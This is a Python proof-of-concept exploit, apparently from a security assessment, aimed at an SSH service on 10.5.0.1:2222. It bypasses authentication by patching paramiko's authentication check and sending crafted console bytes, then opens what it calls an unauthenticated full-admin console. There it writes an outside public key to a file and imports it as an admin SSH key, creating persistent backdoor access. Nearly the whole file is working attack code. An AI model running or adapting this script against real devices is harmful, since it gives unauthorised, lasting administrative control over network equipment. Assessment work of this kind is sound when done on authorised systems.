#!/usr/bin/env python3
# i006: prove SSH-key insertion end-to-end over the unauth full-admin console.
import socket, time, re, sys
import paramiko

HOST, PORT = "10.5.0.1", 2222
identity = b"0"; mask = b"4294967295"; veof = b"\x04"

PUB = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMXxH9hGoWVrsbmth+Am37KP4CgLDgKyCIZtViYIr60L cairn-assessment-2026-12-10"

def admin_console():
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    try:
        t.auth_password("-2", "x")
    except Exception:
        pass
    t.renegotiate_keys()
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass
    chan = t.open_session(timeout=10)
    chan.get_pty(term="vt100", width=200, height=50)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)
    buf = b""; end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:
                chan.send(b"\x1b[24;80R"); buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf:
                break
        time.sleep(0.02)
    return t, chan

def run(chan, cmd, settle=1.2, tmo=18):
    chan.send(cmd.encode() + b"\r")
    b = b""; end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b:
                break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready():
        b += chan.recv(65536)
    x = b.decode(errors="replace")
    x = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", x)
    return x

if __name__ == "__main__":
    t, chan = admin_console()
    print("[+] unauth full-admin console up")

    # Step 0: baseline - ensure no existing keys
    print("\n===== BASELINE: /user ssh-keys print =====")
    print(run(chan, "/user ssh-keys print"))

    # Step 1: write the pubkey line to a file
    print("\n===== STEP1: /file set cairn.pub contents=\"<pub>\" =====")
    print(run(chan, '/file set cairn.pub contents="%s"' % PUB))

    print("\n===== STEP1 verify: /file print detail where name=\"cairn.pub\" =====")
    print(run(chan, '/file print detail where name="cairn.pub"'))

    # Step 2: import
    print("\n===== STEP2: /user ssh-keys import public-key-file=cairn.pub user=admin =====")
    print(run(chan, "/user ssh-keys import public-key-file=cairn.pub user=admin"))

    # Step 3: print keys
    print("\n===== STEP3: /user ssh-keys print detail =====")
    print(run(chan, "/user ssh-keys print detail"))

    t.close()
